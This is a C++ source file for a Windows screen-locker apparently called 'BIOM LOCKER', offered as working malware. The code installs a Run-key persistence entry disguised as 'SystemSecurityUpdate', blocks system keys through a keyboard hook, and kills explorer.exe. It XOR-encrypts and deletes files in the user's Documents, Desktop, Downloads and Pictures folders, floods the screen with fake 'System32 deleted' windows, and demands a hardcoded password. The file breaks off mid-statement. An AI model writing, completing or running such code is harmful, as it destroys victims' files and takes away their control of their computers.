 // language: C++, file: locker.cpp, target: Windows 11, MSVC

#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN

#include <windows.h>
#include <shlobj.h>
#include <string>
#include <vector>
#include <fstream>
#include <filesystem>
#include <thread>
#include <chrono>
#include <tlhelp32.h>
#include <random>
#include <mmsystem.h>
#include <cmath>

#pragma comment(lib, "winmm.lib")

namespace fs = std::filesystem;

static const wchar_t* MAIN_CLASS = L"BiomMain";
static const wchar_t* FAKE_CMD_CLASS = L"FakeCmd";
static const wchar_t* FAKE_TXT_CLASS = L"FakeTxt";
static const wchar_t* SPAM_CLASS = L"SpamErr";

static const char* MASTER_PASSWORD = "0190";

static int g_stage = 0; 
static int g_timer_ticks = 0;
static std::string g_input;
static bool g_unlocked = false;
static HWND g_hwnd = nullptr;
static HHOOK g_kbHook = nullptr;
static bool g_running = true;
static float g_rgb_hue = 0.0f;

static int g_delay_seconds = 600;
static bool g_input_enabled = false;

void InstallPersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t self[MAX_PATH];
        GetModuleFileNameW(nullptr, self, MAX_PATH);
        RegSetValueExW(hKey, L"SystemSecurityUpdate", 0, REG_SZ, (BYTE*)self, (DWORD)((wcslen(self) + 1) * sizeof(wchar_t)));
        RegCloseKey(hKey);
    }
}

void PlayQuietMusic() {
    wchar_t exePath[MAX_PATH];
    GetModuleFileNameW(nullptr, exePath, MAX_PATH);
    fs::path dir = fs::path(exePath).parent_path();
    fs::path musicPath = dir / L"music.wav";
    if (!fs::exists(musicPath)) musicPath = dir / L"music.mp3";
    if (fs::exists(musicPath)) {
        std::wstring cmd = L"open \"" + musicPath.wstring() + L"\" type mpegvideo alias bgm";
        mciSendStringW(cmd.c_str(), nullptr, 0, nullptr);
        mciSendStringW(L"setaudio bgm volume to 200", nullptr, 0, nullptr);
        mciSendStringW(L"play bgm repeat", nullptr, 0, nullptr);
    }
}
void StopMusic() { mciSendStringW(L"close bgm", nullptr, 0, nullptr); }

static void EncryptFile(const fs::path& p) {
    std::error_code ec;
    if (!fs::is_regular_file(p, ec)) return;
    auto ext = p.extension().wstring();
    if (ext == L".locked" || ext == L".exe" || ext == L".dll" || ext == L".sys") return;
    auto sz = fs::file_size(p, ec);
    if (ec || sz == 0 || sz > 50 * 1024 * 1024) return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    std::ofstream out(p.wstring() + L".locked", std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}
static void EncryptDirectory(const fs::path& root) {
    std::error_code ec;
    for (auto& e : fs::recursive_directory_iterator(root, fs::directory_options::skip_permission_denied, ec)) {
        if (ec) continue;
        try { EncryptFile(e.path()); } catch (...) {}
    }
}
static void DecryptFile(const fs::path& p) {
    std::error_code ec;
    if (p.extension() != L".locked") return;
    std::ifstream in(p, std::ios::binary);
    if (!in) return;
    std::vector<char> data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
    in.close();
    for (auto& c : data) c ^= 0x5A;
    auto orig = p.wstring();
    orig = orig.substr(0, orig.size() - 7);
    std::ofstream out(orig, std::ios::binary);
    out.write(data.data(), data.size());
    out.close();
    fs::remove(p, ec);
}
static void DecryptAllRoots() {
    wchar_t profile[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
        for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
            fs::path p = std::wstring(profile) + sub;
            std::error_code ec;
            if (!fs::exists(p, ec)) continue;
            for (auto& e : fs::recursive_directory_iterator(p, fs::directory_options::skip_permission_denied, ec)) {
                if (ec) continue;
                if (e.path().extension() == L".locked") {
                    try { DecryptFile(e.path()); } catch (...) {}
                }
            }
        }
    }
}

void RemovePersistence() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, L"SystemSecurityUpdate");
        RegCloseKey(hKey);
    }
}

static bool CheckPassword(const std::string& input) { return input == MASTER_PASSWORD; }

static LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && !g_unlocked) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (k->vkCode == VK_LWIN || k->vkCode == VK_RWIN || k->vkCode == VK_ESCAPE || k->vkCode == VK_F4) return 1;
            if (k->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}

static void KillExplorer() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return;
    PROCESSENTRY32W pe; pe.dwSize = sizeof(pe);
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                if (p) { TerminateProcess(p, 0); CloseHandle(p); }
            }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
}

static int g_cmd_line = 0;
static LRESULT CALLBACK CmdProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(12, 12, 12));
        FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(0, 255, 0)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(16, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f);
        const wchar_t* lines[] = {
            L"Microsoft Windows [Version 10.0.26200]",
            L"C:\\Windows\\system32> del /f /s /q *.*",
            L"Deleting kernel32.dll... [OK]",
            L"Deleting user32.dll... [OK]",
            L"Deleting ntoskrnl.exe... [OK]",
            L"SYSTEM32 DELETED. SYSTEM FAILURE."
        };
        int y = 10;
        for (int i = 0; i <= g_cmd_line && i < 6; i++) { TextOutW(dc, 10, y, lines[i], (int)wcslen(lines[i])); y += 20; }
        SelectObject(dc, old); DeleteObject(f);
        EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
static LRESULT CALLBACK TxtProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(255, 255, 255));
        FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(0, 0, 0)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(14, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f);
        RECT rt = r; rt.left = 10; rt.top = 10;
        DrawTextW(dc, L"BIOM HACKER MANIFESTO\n\nWe are Anonymous.\nWe do not forgive.\nWe do not forget.\nExpect us.\n\nYOUR FILES ARE ENCRYPTED.", -1, &rt, DT_LEFT | DT_TOP);
        SelectObject(dc, old); DeleteObject(f);
        EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

void SpawnChaosWindows() {
    WNDCLASSW wcCmd = {0}; wcCmd.lpfnWndProc = CmdProc; wcCmd.hInstance = GetModuleHandle(nullptr); wcCmd.hCursor = LoadCursor(nullptr, IDC_ARROW); wcCmd.lpszClassName = FAKE_CMD_CLASS; RegisterClassW(&wcCmd);
    WNDCLASSW wcTxt = {0}; wcTxt.lpfnWndProc = TxtProc; wcTxt.hInstance = GetModuleHandle(nullptr); wcTxt.hCursor = LoadCursor(nullptr, IDC_ARROW); wcTxt.lpszClassName = FAKE_TXT_CLASS; RegisterClassW(&wcTxt);

    std::thread([]{
        std::mt19937 gen(std::random_device{}());
        std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 400);
        std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 300);

        for (int i = 0; i < 5; i++) {
            CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, FAKE_CMD_CLASS, L"Command Prompt", WS_POPUP | WS_VISIBLE | WS_CAPTION | WS_SYSMENU, disX(gen), disY(gen), 500, 300, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
            Sleep(200);
        }
        for (int i = 0; i < 5; i++) {
            CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, FAKE_TXT_CLASS, L"manifesto.txt - Notepad", WS_POPUP | WS_VISIBLE | WS_CAPTION | WS_SYSMENU, disX(gen), disY(gen), 400, 400, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
            Sleep(200);
        }
    }).detach();

    std::thread([]{
        while (g_stage == 1) {
            Sleep(300);
            g_cmd_line++;
            HWND hCmd = FindWindowExW(nullptr, nullptr, FAKE_CMD_CLASS, nullptr);
            while (hCmd) { InvalidateRect(hCmd, nullptr, FALSE); hCmd = FindWindowExW(nullptr, hCmd, FAKE_CMD_CLASS, nullptr); }
        }
    }).detach();
}

static LRESULT CALLBACK SpamWndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    if (m == WM_PAINT) {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        HBRUSH bg = CreateSolidBrush(RGB(150, 0, 0));
        FillRect(dc, &r, bg); DeleteObject(bg);
        SetTextColor(dc, RGB(255, 255, 255)); SetBkMode(dc, TRANSPARENT);
        HFONT f = CreateFontW(16, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
        HFONT old = (HFONT)SelectObject(dc, f);
        DrawTextW(dc, L"ERROR 404", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
        SelectObject(dc, old); DeleteObject(f);
        EndPaint(h, &ps); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}

void SpawnStorm() {
    WNDCLASSW wc = {0}; wc.lpfnWndProc = SpamWndProc; wc.hInstance = GetModuleHandle(nullptr); wc.hCursor = LoadCursor(nullptr, IDC_ARROW); wc.lpszClassName = SPAM_CLASS; RegisterClassW(&wc);
    std::mt19937 gen(std::random_device{}());
    std::uniform_int_distribution<> disX(0, GetSystemMetrics(SM_CXSCREEN) - 100);
    std::uniform_int_distribution<> disY(0, GetSystemMetrics(SM_CYSCREEN) - 100);
    for (int i = 0; i < 100; i++) {
        CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, SPAM_CLASS, L"Error", WS_POPUP | WS_VISIBLE, disX(gen), disY(gen), 100, 100, nullptr, nullptr, GetModuleHandle(nullptr), nullptr);
    }
    std::thread([]{
        std::mt19937 gen(std::random_device{}());
        std::uniform_int_distribution<> dx(-15, 15);
        std::uniform_int_distribution<> dy(-15, 15);
        while (g_running && g_stage == 1) {
            HWND hSpam = FindWindowExW(nullptr, nullptr, SPAM_CLASS, nullptr);
            while (hSpam) {
                RECT r; GetWindowRect(hSpam, &r);
                SetWindowPos(hSpam, HWND_TOPMOST, r.left + dx(gen), r.top + dy(gen), 100, 100, SWP_NOACTIVATE);
                hSpam = FindWindowExW(nullptr, hSpam, SPAM_CLASS, nullptr);
            }
            Sleep(10);
        }
    }).detach();
}

COLORREF GetRgbColor(float hue) {
    float r = 0, g = 0, b = 0;
    float h = hue * 6.0f;
    int i = (int)floor(h);
    float f = h - i;
    float q = 1.0f - f;
    switch (i % 6) {
        case 0: r = 1; g = f; b = 0; break;
        case 1: r = q; g = 1; b = 0; break;
        case 2: r = 0; g = 1; b = f; break;
        case 3: r = 0; g = q; b = 1; break;
        case 4: r = f; g = 0; b = 1; break;
        case 5: r = 1; g = 0; b = q; break;
    }
    return RGB((int)(r * 255), (int)(g * 255), (int)(b * 255));
}

static LRESULT CALLBACK WndProc(HWND h, UINT m, WPARAM w, LPARAM l) {
    switch (m) {
    case WM_CREATE: ShowCursor(FALSE); return 0;
    case WM_CHAR: {
        if (g_unlocked || g_stage != 3 || !g_input_enabled) return 0;
        wchar_t ch = (wchar_t)w;
        if (rand() % 100 < 30) { MessageBeep(MB_ICONERROR); InvalidateRect(h, nullptr, TRUE); return 0; }
        if (rand() % 100 < 10) { if (ch >= 32 && ch < 127 && g_input.size() < 64) g_input.push_back((char)ch); }
        if (ch == VK_BACK) { if (!g_input.empty()) g_input.pop_back(); }
        else if (ch == VK_RETURN) {
            if (CheckPassword(g_input)) {
                g_unlocked = true; g_running = false; StopMusic(); DecryptAllRoots();
                RemovePersistence();
                HWND hSpam = FindWindowExW(nullptr, nullptr, SPAM_CLASS, nullptr);
                while (hSpam) { HWND next = FindWindowExW(nullptr, hSpam, SPAM_CLASS, nullptr); DestroyWindow(hSpam); hSpam = next; }
                InvalidateRect(h, nullptr, TRUE);
            } else { g_input.clear(); MessageBeep(MB_ICONERROR); }
        } else if (ch >= 32 && ch < 127 && g_input.size() < 64) { g_input.push_back((char)ch); }
        InvalidateRect(h, nullptr, TRUE); return 0;
    }
    case WM_TIMER: {
        g_timer_ticks++;
        g_rgb_hue += 0.01f;
        if (g_rgb_hue > 1.0f) g_rgb_hue -= 1.0f;

        if (g_stage == 0 && g_timer_ticks > 30) { g_stage = 1; SpawnChaosWindows(); SpawnStorm(); } 
        else if (g_stage == 1 && g_timer_ticks > 60) { g_stage = 2; g_timer_ticks = 0; } 
        else if (g_stage == 2 && g_timer_ticks > 20) { g_stage = 3; g_timer_ticks = 0; }
        
        if (g_stage == 3 && !g_unlocked && !g_input_enabled) {
            static int last_tick = 0;
            if (g_timer_ticks - last_tick >= 20) {
                last_tick = g_timer_ticks;
                g_delay_seconds--;
                if (g_delay_seconds <= 0) {
                    g_input_enabled = true;
                }
            }
        }
        InvalidateRect(h, nullptr, FALSE); return 0;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps; HDC dc = BeginPaint(h, &ps);
        RECT r; GetClientRect(h, &r);
        
        if (g_stage == 1 || g_stage == 3) {
            HBRUSH bg = CreateSolidBrush(GetRgbColor(g_rgb_hue));
            FillRect(dc, &r, bg); DeleteObject(bg);
        } else {
            HBRUSH bg = CreateSolidBrush(RGB(0, 0, 0));
            FillRect(dc, &r, bg); DeleteObject(bg);
        }
        SetBkMode(dc, TRANSPARENT);

        if (g_stage == 0) {
            SetTextColor(dc, RGB(0, 255, 0));
            HFONT f = CreateFontW(40, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            DrawTextW(dc, L"hello my biom haha hack divace", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f);
        } else if (g_stage == 2) {
            SetTextColor(dc, RGB(255, 255, 255));
            HFONT f = CreateFontW(24, 0, 0, 0, FW_NORMAL, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Consolas");
            HFONT old = (HFONT)SelectObject(dc, f);
            RECT r2 = r; r2.left = 50; r2.top = 50;
            DrawTextW(dc, L"BIOS v4.0.1 - Initializing...", -1, &r2, DT_LEFT | DT_SINGLELINE);
            r2.top += 40; DrawTextW(dc, L"Loading System Services...", -1, &r2, DT_LEFT | DT_SINGLELINE);
            r2.top += 40; DrawTextW(dc, L"Checking disk C: ... FATAL ERROR", -1, &r2, DT_LEFT | DT_SINGLELINE);
            r2.top += 40; DrawTextW(dc, L"WARNING: System32 deleted.", -1, &r2, DT_LEFT | DT_SINGLELINE);
            SelectObject(dc, old); DeleteObject(f);
        } else if (g_stage == 3) {
            SetTextColor(dc, RGB(0, 0, 0));
            HFONT f1 = CreateFontW(60, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
            HFONT old = (HFONT)SelectObject(dc, f1);
            RECT rt = r; rt.top += 50;
            DrawTextW(dc, L"BIOM LOCKER WIN", -1, &rt, DT_CENTER | DT_SINGLELINE | DT_TOP);
            SelectObject(dc, old); DeleteObject(f1);

            if (!g_unlocked) {
                SetTextColor(dc, RGB(0, 0, 0));
                HFONT f2 = CreateFontW(24, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
                SelectObject(dc, f2);
                RECT r2 = r; r2.top = r.bottom / 2;
                DrawTextW(dc, L"SYSTEM32 DELETED. FILES ENCRYPTED.", -1, &r2, DT_CENTER | DT_SINGLELINE);
                
                r2.top += 40; 
                if (!g_input_enabled) {
                    int mins = g_delay_seconds / 60;
                    int secs = g_delay_seconds % 60;
                    wchar_t time_str[32];
                    swprintf(time_str, 32, L"SYSTEM RESTORING... PLEASE WAIT: %02d:%02d", mins, secs);
                    DrawTextW(dc, time_str, -1, &r2, DT_CENTER | DT_SINGLELINE);
                } else {
                    DrawTextW(dc, L"Enter key to restore:", -1, &r2, DT_CENTER | DT_SINGLELINE);
                    
                    r2.top += 30; r2.left = r.right / 2 - 150; r2.right = r.right / 2 + 150; r2.bottom = r2.top + 40;
                    HBRUSH box = CreateSolidBrush(RGB(255, 255, 255)); HPEN pen = CreatePen(PS_SOLID, 2, RGB(0, 0, 0));
                    HBRUSH oldb = (HBRUSH)SelectObject(dc, box); HPEN oldp = (HPEN)SelectObject(dc, pen);
                    Rectangle(dc, r2.left, r2.top, r2.right, r2.bottom);
                    SelectObject(dc, oldb); SelectObject(dc, oldp); DeleteObject(box); DeleteObject(pen);
                    SetTextColor(dc, RGB(0, 0, 0));
                    std::wstring masked(g_input.size(), L'*');
                    RECT rt2 = r2; DrawTextW(dc, masked.c_str(), -1, &rt2, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
                }
                SelectObject(dc, old); DeleteObject(f2);
            } else {
                SetTextColor(dc, RGB(0, 0, 0));
                HFONT f3 = CreateFontW(48, 0, 0, 0, FW_BOLD, 0, 0, 0, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, 0, 0, 0, L"Segoe UI");
                SelectObject(dc, f3);
                RECT r3 = r; r3.top = r.bottom / 2;
                DrawTextW(dc, L"RECOVERY SUCCESSFUL", -1, &r3, DT_CENTER | DT_SINGLELINE);
                SelectObject(dc, old); DeleteObject(f3);
                std::thread([]{
                    std::this_thread::sleep_for(std::chrono::seconds(2));
                    PostMessageW(g_hwnd, WM_CLOSE, 0, 0);
                }).detach();
            }
        }
        EndPaint(h, &ps); return 0;
    }
    case WM_CLOSE: if (g_unlocked) { ShowCursor(TRUE); DestroyWindow(h); } return 0;
    case WM_DESTROY: PostQuitMessage(0); return 0;
    }
    return DefWindowProcW(h, m, w, l);
}
}
int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, LPWSTR, int) {
    CreateMutexW(nullptr, TRUE, L"BiomMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;
    srand((unsigned int)time(NULL));

    InstallPersistence();

    PlayQuietMusic();
    g_kbHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, GetModuleHandle(nullptr), 0);
    KillExplorer();

    std::thread([]{
        wchar_t profile[MAX_PATH];
        if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_PROFILE, nullptr, 0, profile))) {
            for (auto sub : {L"\\Documents", L"\\Desktop", L"\\Downloads", L"\\Pictures"}) {
                fs::path p = std::wstring(profile) + sub;
                std::error_code ec;
                if (fs::exists(p, ec)) EncryptDirectory(p);
            }
        }
    }).detach();

    WNDCLASSW wc = {0}; 
    wc.lpfnWndProc = WndProc; 
    wc.hInstance = hInst; 
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW); 
    wc.lpszClassName = MAIN_CLASS; 
    RegisterClassW(&wc);

    g_hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, MAIN_CLASS, L"System", WS_POPUP | WS_VISIBLE, 0, 0, GetSystemMetrics(SM_CXSCREEN)
